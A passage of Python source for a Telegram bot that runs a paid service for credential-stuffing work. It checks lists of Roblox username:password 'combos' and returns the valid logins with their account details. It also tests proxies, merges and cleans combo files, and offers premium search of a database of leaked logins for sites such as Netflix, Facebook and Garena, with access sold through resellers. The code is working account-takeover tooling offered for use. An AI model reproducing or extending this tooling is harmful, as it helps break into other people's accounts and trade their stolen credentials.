                            f"• Valid: `{self.valid_accounts}`\n"
                            f"• Success rate: `{(self.valid_accounts/self.checked_count*100):.1f}%`\n"
                            f"• Status: `Running...`",
                            parse_mode="Markdown"
                        )
                    except:
                        pass
                
                await asyncio.sleep(0.5)
        
        return results

# ==================== ASYNCHRONOUS CHECKER FUNCTIONS ====================
async def run_proxy_checker_async(update: Update, context: CallbackContext, proxies: List[str], timeout: int, threads: int):
    """Run proxy checker asynchronously in background."""
    user_id = update.effective_user.id
    
    # Limit to 500
    if len(proxies) > CHECKER_LIMIT:
        proxies = proxies[:CHECKER_LIMIT]
    
    task_id = f"proxy_{user_id}_{int(time.time())}"
    ACTIVE_CHECKERS[user_id] = {
        'task_id': task_id,
        'status': 'running',
        'started': datetime.datetime.now().isoformat(),
        'total': len(proxies)
    }
    
    try:
        checker = ProxyChecker()
        await checker.check_proxies_async(proxies, timeout, threads, update, context)
        
        # Send results
        if checker.working_proxies:
            timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"working_proxies_{timestamp}.txt"
            filepath = GENERATED_DIR / filename
            
            with open(filepath, 'w', encoding='utf-8') as f:
                for proxy_info in checker.working_proxies:
                    f.write(f"{proxy_info['proxy']}\n")
            
            with open(filepath, 'rb') as f:
                await update.message.reply_document(
                    document=InputFile(f, filename=filename),
                    caption=f"✅ Proxy Check Complete!\n• Checked: `{len(proxies)}`\n• Working: `{len(checker.working_proxies)}`",
                    parse_mode="Markdown"
                )
            
            asyncio.create_task(delete_generated_file(filepath))
        else:
            await update.message.reply_text(
                f"❌ No working proxies found!\n• Checked: `{len(proxies)}`",
                parse_mode="Markdown"
            )
            
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
    finally:
        ACTIVE_CHECKERS.pop(user_id, None)

async def run_roblox_checker_async(update: Update, context: CallbackContext, accounts: List[str]):
    """Run Roblox checker asynchronously in background."""
    user_id = update.effective_user.id
    
    # Limit to 500
    if len(accounts) > CHECKER_LIMIT:
        accounts = accounts[:CHECKER_LIMIT]
    
    task_id = f"roblox_{user_id}_{int(time.time())}"
    ACTIVE_CHECKERS[user_id] = {
        'task_id': task_id,
        'status': 'running',
        'started': datetime.datetime.now().isoformat(),
        'total': len(accounts)
    }
    
    try:
        checker = RobloxChecker()
        results = await checker.check_accounts(accounts, update, context)
        
        if results:
            timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
            filename = f"roblox_valid_accounts_{timestamp}.txt"
            filepath = GENERATED_DIR / filename
            
            with open(filepath, 'w', encoding='utf-8') as f:
                for result in results:
                    f.write(f"Username: {result.get('USER')}\n")
                    f.write(f"Password: {result.get('PASS')}\n")
                    f.write(f"UserID: {result.get('UserID')}\n")
                    f.write(f"Display Name: {result.get('DisplayName')}\n")
                    f.write(f"Join Date: {result.get('JoinDate')}\n")
                    f.write(f"Friends: {result.get('FriendCount')}\n")
                    f.write(f"Followers: {result.get('FollowerCount')}\n")
                    f.write("-" * 50 + "\n")
            
            with open(filepath, 'rb') as f:
                await update.message.reply_document(
                    document=InputFile(f, filename=filename),
                    caption=f"✅ Roblox Check Complete!\n• Checked: `{len(accounts)}`\n• Valid: `{len(results)}`",
                    parse_mode="Markdown"
                )
            
            asyncio.create_task(delete_generated_file(filepath))
        else:
            await update.message.reply_text(
                f"❌ No valid Roblox accounts found!\n• Checked: `{len(accounts)}`",
                parse_mode="Markdown"
            )
            
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
    finally:
        ACTIVE_CHECKERS.pop(user_id, None)

# ==================== LOOKUP FUNCTIONS ====================
def lookup_player(role_id: str, zone_id: str) -> dict:
    payload = {
        "role_id": role_id,
        "zone_id": zone_id
    }
    try:
        response = requests.post(LOOKUP_API_URL, json=payload, timeout=30)
        response.raise_for_status()
        data = response.json()
        return data.get("player_data", {}) if data.get("status") == "success" else None
    except Exception as e:
        logging.error(f"Lookup API Request failed: {str(e)}")
        return None

def format_last_login(last_login_str: str) -> str:
    if not last_login_str or last_login_str == "—":
        return "N/A"

    try:
        last_login = datetime.datetime.strptime(last_login_str, "%Y-%m-%d %H:%M:%S")
        now = datetime.datetime.now()
        delta = now - last_login

        days = delta.days
        hours, remainder = divmod(delta.seconds, 3600)
        minutes, _ = divmod(remainder, 60)

        time_ago = []
        if days > 0:
            time_ago.append(f"{days}d")
        if hours > 0:
            time_ago.append(f"{hours}h")
        if minutes > 0 and days == 0:
            time_ago.append(f"{minutes}m")

        return f"{last_login_str} ({' '.join(time_ago)} ago) PHT"
    except:
        return f"{last_login_str} (time formatting failed)"

def format_lookup_result(player_data: dict, role_id: str, zone_id: str) -> str:
    if not player_data:
        return "❌ No player data found or API error occurred"

    name = str(player_data.get("nickname", "—"))
    creation = str(player_data.get("create_time", "—"))
    level = str(player_data.get("level", "—"))
    current_rank = str(player_data.get("current_rank", "—"))
    high_rank = str(player_data.get("high_rank", "—"))
    hero_count = str(player_data.get("hero_count", "—"))
    skin_count = str(player_data.get("skin_count", "—"))
    is_starlight = "Yes" if player_data.get("is_starlight", False) else "No"
    squad = str(player_data.get("squad", "—"))
    collector_tier = str(player_data.get("collector_tier", "—"))

    affinity = player_data.get("affinity", "Gold")
    if not isinstance(affinity, str):
        affinity = "Gold"

    country = player_data.get("create_account_country", "ph")
    if not isinstance(country, str):
        country = "ph"
    country = country.lower()

    server = player_data.get("server", "ph")
    if not isinstance(server, str):
        server = "ph"
    server = server.lower()

    is_banned = "Yes" if player_data.get("is_banned", False) else "No"
    last_login = format_last_login(str(player_data.get("last_login", "—")))

    hero_history = player_data.get("hero_history", [])
    if not isinstance(hero_history, list):
        hero_history_str = "—"
    else:
        hero_history_str = ", ".join(str(h) for h in hero_history[:5]) if len(hero_history) >= 5 else "—"

    output = f"""━━━━━━━━━━━━━━━━━━━━━━
✨ VALID HIT #1
━━━━━━━━━━━━━━━━━━━━━━
👤 Name: {name}
🆔 Role ID: {role_id}
🌐 Zone ID: {zone_id}
📅 Creation: {creation}
💿 Level: {level}
🏅 Rank: {current_rank}
🏆 High Rank: {high_rank}
🎖️ Heroes: {hero_count}/154
🎨 Skins: {skin_count}/1134
⭐️ Starlight: {is_starlight} ⭐
👑 Squad: {squad}
🎗️ Collector: {collector_tier}
🫂 Affinity: {affinity}
📍 Country: {country}
🌍 Region: {server}
🔍 Ban: {is_banned}
⏰ Last Login: {last_login}
📥 History: {hero_history_str}
━━━━━━━━━━━━━━━━━━━━━━
🔐 Login: N/A"""

    return output

# ==================== COOLDOWN FUNCTIONS ====================
def is_on_cooldown(user_id):
    last_time = USER_COOLDOWN.get(user_id, 0)
    return time.time() - last_time < COOLDOWN_SECONDS

def set_cooldown(user_id):
    USER_COOLDOWN[user_id] = time.time()

def remaining_cooldown(user_id):
    last_time = USER_COOLDOWN.get(user_id, 0)
    elapsed = time.time() - last_time
    return max(0, int(COOLDOWN_SECONDS - elapsed))

# ==================== KEYWORD STATS FUNCTIONS ====================
def save_keyword_stats():
    with open(KEYWORD_STATS_FILE, "w", encoding="utf-8") as f:
        json.dump(KEYWORD_STATS, f)

def load_keyword_stats():
    global KEYWORD_STATS
    try:
        with open(KEYWORD_STATS_FILE, "r", encoding="utf-8") as f:
            KEYWORD_STATS = json.load(f)
    except (FileNotFoundError, json.JSONDecodeError):
        KEYWORD_STATS = {}

# ==================== DATA LOADING FUNCTIONS ====================
def load_existing_data():
    global USER_ACCESS, ACCESS_KEYS, USED_KEYS, USER_STATS, USER_ROLES, AUTO_APPROVE_KEYS
    
    if os.path.exists(ACCESS_FILE):
        try:
            with open(ACCESS_FILE, "r") as f:
                data = json.load(f)
                
                if "user_roles" in data:
                    USER_ROLES.update({int(k): v for k, v in data["user_roles"].items()})
                
                if "auto_approve_keys" in data:
                    AUTO_APPROVE_KEYS = data["auto_approve_keys"]
                
                if "users" in data:
                    for user in data["users"]:
                        user_id = user["user_id"]
                        if user["access_expires"] is None:
                            USER_ACCESS[user_id] = None
                        else:
                            expire_date = datetime.datetime.fromisoformat(user["access_expires"].replace('Z', '+00:00'))
                            USER_ACCESS[user_id] = expire_date.timestamp()
                        
                        USER_STATS[user_id] = {"generations": user.get("generations", 0), "last_active": user.get("last_active")}
                        if user_id not in USER_ROLES:
                            USER_ROLES[user_id] = user.get("role", "user")
                else:
                    USER_ACCESS = {int(k): (v if v is None else float(v)) for k, v in data.get("user_access", {}).items()}
                    USER_STATS = {int(k): v for k, v in data.get("user_stats", {}).items()}
                    ACCESS_KEYS = data.get("access_keys", {})
                    USED_KEYS = set(data.get("used_keys", []))
                    for uid in USER_ACCESS.keys():
                        if uid == ADMIN_ID:
                            USER_ROLES[uid] = "owner"
                        elif uid not in USER_ROLES:
                            USER_ROLES[uid] = "user"

            logging.info(f"Loaded {len(USER_ACCESS)} existing users from access.json")
        except Exception as e:
            logging.error(f"Error loading access.json: {e}")
    
    if os.path.exists(KEYS_FILE):
        try:
            with open(KEYS_FILE, "r") as f:
                data = json.load(f)
                if "keys" in data:
                    for key_data in data["keys"]:
                        key = key_data["key"]
                        if not key_data.get("used", False):
                            ACCESS_KEYS[key] = {
                                "expires_at": None,
                                "days": key_data.get("days", 30),
                                "created_by": key_data.get("created_by", ADMIN_ID),
                                "auto_approve": key_data.get("auto_approve", AUTO_APPROVE_KEYS)
                            }
                        else:
                            USED_KEYS.add(key)
            logging.info(f"Loaded {len(ACCESS_KEYS)} available keys from keys.json")
        except Exception as e:
            logging.error(f"Error loading keys.json: {e}")

    USER_ROLES[ADMIN_ID] = "owner"
    logging.info(f"Loaded {len(USER_ROLES)} user roles.")

def save_access():
    users_data = []
    for user_id, access_timestamp in USER_ACCESS.items():
        expires_str = datetime.datetime.fromtimestamp(access_timestamp).isoformat() + 'Z' if access_timestamp is not None else None
        users_data.append({
            "user_id": user_id,
            "access_expires": expires_str,
            "generations": USER_STATS.get(user_id, {}).get("generations", 0),
            "last_active": USER_STATS.get(user_id, {}).get("last_active"),
            "role": USER_ROLES.get(user_id, "user")
        })

    data = {
        "users": users_data,
        "access_keys": ACCESS_KEYS,
        "used_keys": list(USED_KEYS),
        "user_roles": {str(k): v for k, v in USER_ROLES.items()},
        "auto_approve_keys": AUTO_APPROVE_KEYS
    }
    
    with open(ACCESS_FILE, "w") as f:
        json.dump(data, f, indent=2)

# ==================== UPLOAD HANDLERS ====================
async def upload_to_database(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not is_at_least_role(user_id, "reseller"):
        if update.callback_query:
            await update.callback_query.answer("❌ Access Denied!", show_alert=True)
            await current_message.edit_text("❌ Access Denied! Only resellers and admin can upload files.", parse_mode="Markdown")
        else:
            await current_message.reply_text("❌ Access Denied! Only resellers and admin can upload files.", parse_mode="Markdown")
        return

    AWAITING_UPLOAD_DATABASE.add(user_id)
    
    keyboard = []
    for db_name in DATABASE_FILES.keys():
        keyboard.append([InlineKeyboardButton(db_name, callback_data=f"upload_target:{db_name}")])
    keyboard.append([InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")])
    
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    message_text = (
        "📤 *Upload to Database* 📤\n\n"
        "Select which database you want to upload to:\n\n"
        "⚠️ *Note:* Uploaded lines will be appended to the selected database."
    )
    
    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_upload_target(update: Update, context: CallbackContext):
    query = update.callback_query
    await query.answer()
    
    user_id = query.from_user.id
    if user_id not in AWAITING_UPLOAD_DATABASE:
        return
    
    target_db = query.data.replace("upload_target:", "")
    context.user_data['upload_target_db'] = target_db
    AWAITING_UPLOAD_DATABASE.discard(user_id)
    AWAITING_UPLOAD_FILE.add(user_id)
    
    await query.message.edit_text(
        f"✅ Target Database: `{target_db}`\n\n"
        "Now please upload your `.txt` file.\n\n"
        "📋 *Format:* One combo per line\n"
        "📁 *Accepted:* Only .txt files\n\n"
        "🔄 *Auto-Processing:* URLs will be removed and duplicates will be filtered.\n\n"
        "Send the file now:",
        parse_mode="Markdown"
    )

async def handle_upload_file(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_UPLOAD_FILE:
        return

    document = update.message.document
    
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text(
            "❌ Invalid File Type!\n\n"
            "Please upload a `.txt` file only.",
            parse_mode="Markdown"
        )
        return

    target_db = context.user_data.get('upload_target_db')
    if not target_db:
        await update.message.reply_text(
            "❌ Session Expired!\n\n"
            "Please start the upload process again.",
            parse_mode="Markdown"
        )
        AWAITING_UPLOAD_FILE.discard(user_id)
        return

    try:
        progress_msg = await update.message.reply_text(
            "🔄 Processing uploaded file...\n\n"
            "• Removing URLs...\n"
            "• Removing duplicates...",
            parse_mode="Markdown"
        )
        
        file = await document.get_file()
        content = await file.download_as_bytearray()
        lines = content.decode('utf-8').split('\n')
        
        # Clean the lines: remove URLs, duplicates, empty lines
        cleaned_lines, urls_removed, duplicates_removed = clean_and_process_lines(lines)
        
        if not cleaned_lines:
            await progress_msg.edit_text(
                "❌ No Valid Lines Found!\n\n"
                "After processing, no valid combos remain.",
                parse_mode="Markdown"
            )
            AWAITING_UPLOAD_FILE.discard(user_id)
            return
        
        file_path = DATABASE_FILES.get(target_db)
        if not file_path:
            await progress_msg.edit_text(
                "❌ Database Not Found!\n\n"
                "Target database does not exist.",
                parse_mode="Markdown"
            )
            AWAITING_UPLOAD_FILE.discard(user_id)
            return
        
        # Write to database
        with open(file_path, 'a', encoding='utf-8') as f:
            for line in cleaned_lines:
                f.write(line + '\n')
        
        await progress_msg.edit_text(
            f"✅ Upload Successful! ✅\n\n"
            f"• Database: `{target_db}`\n"
            f"• Original lines: `{len(lines)}`\n"
            f"• URLs removed: `{urls_removed}`\n"
            f"• Duplicates removed: `{duplicates_removed}`\n"
            f"• Lines added: `{len(cleaned_lines)}`\n\n"
            f"✨ *Database updated successfully!*",
            parse_mode="Markdown"
        )
        
        logging.info(f"User {user_id} uploaded {len(cleaned_lines)} lines to {target_db}")
        
    except Exception as e:
        await update.message.reply_text(
            f"❌ Upload Failed!\n\nError: `{str(e)}`",
            parse_mode="Markdown"
        )
    
    AWAITING_UPLOAD_FILE.discard(user_id)
    context.user_data.pop('upload_target_db', None)
    await start(update, context)

# ==================== COMBO COMBINER ====================
async def combo_combiner(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not has_access(user_id):
        if update.callback_query:
            await update.callback_query.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Combo Combiner.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Combo Combiner.",
                parse_mode="Markdown"
            )
        return

    AWAITING_COMBO_FILE1.add(user_id)
    
    message_text = (
        "🔗 *Combo Combiner* 🔗\n\n"
        "Combine two combo files into one (removes duplicates automatically).\n\n"
        "📋 *Step 1:*\n"
        "Please upload the **FIRST** `.txt` file.\n\n"
        "⚠️ *Format:* username:password per line"
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_combo_file1(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_COMBO_FILE1:
        return

    document = update.message.document
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Please upload a `.txt` file!", parse_mode="Markdown")
        return

    try:
        file = await document.get_file()
        content = await file.download_as_bytearray()
        lines = [line.strip() for line in content.decode('utf-8').split('\n') if line.strip() and ':' in line]
        
        if not lines:
            await update.message.reply_text("❌ No valid combos found in file!", parse_mode="Markdown")
            return
        
        context.user_data['combo_file1'] = lines
        AWAITING_COMBO_FILE1.discard(user_id)
        AWAITING_COMBO_FILE2.add(user_id)
        
        await update.message.reply_text(
            f"✅ File 1 loaded: `{len(lines)}` combos\n\n"
            "Now upload the **SECOND** `.txt` file:",
            parse_mode="Markdown"
        )
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
        AWAITING_COMBO_FILE1.discard(user_id)

async def handle_combo_file2(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_COMBO_FILE2:
        return

    document = update.message.document
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Please upload a `.txt` file!", parse_mode="Markdown")
        return

    try:
        file = await document.get_file()
        content = await file.download_as_bytearray()
        lines = [line.strip() for line in content.decode('utf-8').split('\n') if line.strip() and ':' in line]
        
        if not lines:
            await update.message.reply_text("❌ No valid combos found in file!", parse_mode="Markdown")
            return
        
        context.user_data['combo_file2'] = lines
        AWAITING_COMBO_FILE2.discard(user_id)
        AWAITING_COMBO_OUTPUT.add(user_id)
        
        await update.message.reply_text(
            f"✅ File 2 loaded: `{len(lines)}` combos\n\n"
            "Now enter the output filename (without extension):",
            parse_mode="Markdown"
        )
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
        AWAITING_COMBO_FILE2.discard(user_id)

async def handle_combo_output(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_COMBO_OUTPUT:
        return

    output_name = update.message.text.strip()
    if not output_name:
        await update.message.reply_text("❌ Please enter a valid filename!", parse_mode="Markdown")
        return

    file1_lines = context.user_data.get('combo_file1', [])
    file2_lines = context.user_data.get('combo_file2', [])
    
    if not file1_lines or not file2_lines:
        await update.message.reply_text("❌ Session expired! Please start over.", parse_mode="Markdown")
        AWAITING_COMBO_OUTPUT.discard(user_id)
        return

    combined = combine_combo_files(file1_lines, file2_lines)
    
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"{output_name}_combined_{timestamp}.txt"
    filepath = GENERATED_DIR / filename
    
    with open(filepath, 'w', encoding='utf-8') as f:
        f.write(f"# Combo Combiner Results\n")
        f.write(f"# File 1: {len(file1_lines)} lines\n")
        f.write(f"# File 2: {len(file2_lines)} lines\n")
        f.write(f"# Total combined: {len(combined)} lines\n")
        f.write(f"# Duplicates removed: {len(file1_lines) + len(file2_lines) - len(combined)}\n")
        f.write(f"# Date: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write("#" + "="*50 + "\n\n")
        for line in combined:
            f.write(line + '\n')
    
    with open(filepath, 'rb') as f:
        caption = (
            f"✅ Combo Combined! ✅\n\n"
            f"📊 Results:\n"
            f"• File 1: `{len(file1_lines)}` combos\n"
            f"• File 2: `{len(file2_lines)}` combos\n"
            f"• Total combined: `{len(combined)}`\n"
            f"• Duplicates removed: `{len(file1_lines) + len(file2_lines) - len(combined)}`\n\n"
            f"📁 File: `{filename}`\n\n"
            f"✨ *Your combined combo file is ready!*"
        )
        await update.message.reply_document(document=InputFile(f, filename=filename), caption=caption, parse_mode="Markdown")
    
    asyncio.create_task(delete_generated_file(filepath))
    
    AWAITING_COMBO_OUTPUT.discard(user_id)
    context.user_data.pop('combo_file1', None)
    context.user_data.pop('combo_file2', None)
    await start(update, context)

# ==================== URL REMOVER ====================
async def url_remover(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not has_access(user_id):
        if update.callback_query:
            await update.callback_query.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the URL Remover.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the URL Remover.",
                parse_mode="Markdown"
            )
        return

    AWAITING_URL_FILE.add(user_id)
    
    message_text = (
        "🌐 *URL Remover* 🌐\n\n"
        "Remove URLs from combo lines.\n\n"
        "📋 *Step 1:*\n"
        "Please upload your `.txt` file.\n\n"
        "⚠️ *Example:*\n"
        "`user:pass https://example.com` → `user:pass`"
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_url_file(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_URL_FILE:
        return

    document = update.message.document
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Please upload a `.txt` file!", parse_mode="Markdown")
        return

    try:
        file = await document.get_file()
        content = await file.download_as_bytearray()
        lines = [line.strip() for line in content.decode('utf-8').split('\n') if line.strip()]
        
        if not lines:
            await update.message.reply_text("❌ File is empty!", parse_mode="Markdown")
            return
        
        context.user_data['url_file_lines'] = lines
        AWAITING_URL_FILE.discard(user_id)
        AWAITING_URL_OUTPUT.add(user_id)
        
        await update.message.reply_text(
            f"✅ File loaded: `{len(lines)}` lines\n\n"
            "Now enter the output filename (without extension):",
            parse_mode="Markdown"
        )
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
        AWAITING_URL_FILE.discard(user_id)

async def handle_url_output(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_URL_OUTPUT:
        return

    output_name = update.message.text.strip()
    if not output_name:
        await update.message.reply_text("❌ Please enter a valid filename!", parse_mode="Markdown")
        return

    lines = context.user_data.get('url_file_lines', [])
    if not lines:
        await update.message.reply_text("❌ Session expired! Please start over.", parse_mode="Markdown")
        AWAITING_URL_OUTPUT.discard(user_id)
        return

    cleaned_lines = []
    urls_removed_count = 0
    
    for line in lines:
        original = line
        cleaned = remove_urls_from_line(line)
        if cleaned != original:
            urls_removed_count += 1
        if cleaned:
            cleaned_lines.append(cleaned)
    
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"{output_name}_cleaned_{timestamp}.txt"
    filepath = GENERATED_DIR / filename
    
    with open(filepath, 'w', encoding='utf-8') as f:
        f.write(f"# URL Remover Results\n")
        f.write(f"# Original lines: {len(lines)}\n")
        f.write(f"# Lines with URLs removed: {urls_removed_count}\n")
        f.write(f"# Final lines: {len(cleaned_lines)}\n")
        f.write(f"# Date: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write("#" + "="*50 + "\n\n")
        for line in cleaned_lines:
            f.write(line + '\n')
    
    with open(filepath, 'rb') as f:
        caption = (
            f"✅ URLs Removed! ✅\n\n"
            f"📊 Results:\n"
            f"• Original lines: `{len(lines)}`\n"
            f"• Lines with URLs removed: `{urls_removed_count}`\n"
            f"• Final lines: `{len(cleaned_lines)}`\n\n"
            f"📁 File: `{filename}`\n\n"
            f"✨ *Your cleaned combo file is ready!*"
        )
        await update.message.reply_document(document=InputFile(f, filename=filename), caption=caption, parse_mode="Markdown")
    
    asyncio.create_task(delete_generated_file(filepath))
    
    AWAITING_URL_OUTPUT.discard(user_id)
    context.user_data.pop('url_file_lines', None)
    await start(update, context)

# ==================== DUPLICATE REMOVER ====================
async def duplicate_remover(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    if not has_access(user_id):
        if update.callback_query:
            await update.callback_query.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Duplicate Remover.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 Premium Access Required!\n\n"
                "You need premium access to use the Duplicate Remover.",
                parse_mode="Markdown"
            )
        return

    AWAITING_DUPLICATE_FILE.add(user_id)
    
    message_text = (
        "🔄 *Duplicate Remover* 🔄\n\n"
        "Remove duplicate lines from your combo file.\n\n"
        "📋 *Step 1:*\n"
        "Please upload your `.txt` file."
    )
    
    keyboard = [[InlineKeyboardButton("⬅️ Cancel", callback_data="cancel_action")]]
    reply_markup = InlineKeyboardMarkup(keyboard)
    
    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_duplicate_file(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_DUPLICATE_FILE:
        return

    document = update.message.document
    if not document.file_name.endswith('.txt'):
        await update.message.reply_text("❌ Please upload a `.txt` file!", parse_mode="Markdown")
        return

    try:
        file = await document.get_file()
        content = await file.download_as_bytearray()
        lines = [line.strip() for line in content.decode('utf-8').split('\n') if line.strip()]
        
        if not lines:
            await update.message.reply_text("❌ File is empty!", parse_mode="Markdown")
            return
        
        context.user_data['duplicate_file_lines'] = lines
        AWAITING_DUPLICATE_FILE.discard(user_id)
        AWAITING_DUPLICATE_OUTPUT.add(user_id)
        
        await update.message.reply_text(
            f"✅ File loaded: `{len(lines)}` lines\n"
            f"📊 Estimated duplicates: `{len(lines) - len(set(lines))}`\n\n"
            "Now enter the output filename (without extension):",
            parse_mode="Markdown"
        )
        
    except Exception as e:
        await update.message.reply_text(f"❌ Error: `{str(e)}`", parse_mode="Markdown")
        AWAITING_DUPLICATE_FILE.discard(user_id)

async def handle_duplicate_output(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
    if user_id not in AWAITING_DUPLICATE_OUTPUT:
        return

    output_name = update.message.text.strip()
    if not output_name:
        await update.message.reply_text("❌ Please enter a valid filename!", parse_mode="Markdown")
        return

    lines = context.user_data.get('duplicate_file_lines', [])
    if not lines:
        await update.message.reply_text("❌ Session expired! Please start over.", parse_mode="Markdown")
        AWAITING_DUPLICATE_OUTPUT.discard(user_id)
        return

    original_count = len(lines)
    unique_lines = remove_duplicates_from_list(lines)
    duplicates_removed = original_count - len(unique_lines)
    
    timestamp = datetime.datetime.now().strftime("%Y%m%d_%H%M%S")
    filename = f"{output_name}_nodup_{timestamp}.txt"
    filepath = GENERATED_DIR / filename
    
    with open(filepath, 'w', encoding='utf-8') as f:
        f.write(f"# Duplicate Remover Results\n")
        f.write(f"# Original lines: {original_count}\n")
        f.write(f"# Duplicates removed: {duplicates_removed}\n")
        f.write(f"# Final unique lines: {len(unique_lines)}\n")
        f.write(f"# Date: {datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
        f.write("#" + "="*50 + "\n\n")
        for line in unique_lines:
            f.write(line + '\n')
    
    with open(filepath, 'rb') as f:
        caption = (
            f"✅ Duplicates Removed! ✅\n\n"
            f"📊 Results:\n"
            f"• Original lines: `{original_count}`\n"
            f"• Duplicates removed: `{duplicates_removed}`\n"
            f"• Final unique lines: `{len(unique_lines)}`\n\n"
            f"📁 File: `{filename}`\n\n"
            f"✨ *Your duplicate-free file is ready!*"
        )
        await update.message.reply_document(document=InputFile(f, filename=filename), caption=caption, parse_mode="Markdown")
    
    asyncio.create_task(delete_generated_file(filepath))
    
    AWAITING_DUPLICATE_OUTPUT.discard(user_id)
    context.user_data.pop('duplicate_file_lines', None)
    await start(update, context)

# ==================== SEARCH HANDLERS ====================
async def start_search(update: Update, context: CallbackContext):
    current_message: Message = update.message if update.message else update.callback_query.message if update.callback_query else None
    if not current_message:
        return

    user_id = update.effective_user.id
    
    if MAINTENANCE_MODE and user_id != ADMIN_ID:
        if update.callback_query:
            await current_message.answer("🛠️ Bot is under maintenance!", show_alert=True)
            await current_message.edit_text(
                "🛠️ Maintenance Mode Active\n\n"
                "The bot is currently undergoing maintenance. Please try again later!",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🛠️ Maintenance Mode Active\n\n"
                "The bot is currently undergoing maintenance. Please try again later!",
                parse_mode="Markdown"
            )
        return

    if not has_access(user_id):
        if update.callback_query:
            await current_message.answer("🔒 Premium Access Required!", show_alert=True)
            await current_message.edit_text(
                "🔒 Premium Access Required!\n\n"
                "You need active premium access to use the database search. Please use an access key or contact @Tanongmoto to purchase access.",
                parse_mode="Markdown"
            )
        else:
            await current_message.reply_text(
                "🔒 Premium Access Required!\n\n"
                "You need active premium access to use the database search. Please use an access key or contact @Tanongmoto to purchase access.",
                parse_mode="Markdown"
            )
        return

    if is_on_cooldown(user_id):
        remaining = remaining_cooldown(user_id)
        await current_message.reply_text(
            f"⏳ Cooldown active! Please wait {remaining} seconds before searching again.",
            parse_mode="Markdown"
        )
        return

    set_cooldown(user_id)
    AWAITING_SEARCH_KEYWORD.add(user_id)
    
    message_text = (
        "🔍 *Database Search* 🔍\n\n"
        "Enter the platform or service you want to search for:\n\n"
        "📋 *Examples:*\n"
        "• `garena.com`\n"
        "• `roblox.com`\n"
        "• `netflix.com`\n"
        "• `facebook.com`\n\n"
        "💡 *Tip:* Be specific for better results!"
    )
    
    keyboard = [[InlineKeyboardButton("❌ Cancel", callback_data="cancel_search_input")]]
    reply_markup = InlineKeyboardMarkup(keyboard)

    if update.callback_query:
        await current_message.edit_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")
    else:
        await current_message.reply_text(message_text, reply_markup=reply_markup, parse_mode="Markdown")

async def handle_search_keyword_input(update: Update, context: CallbackContext):
    user_id = update.message.from_user.id
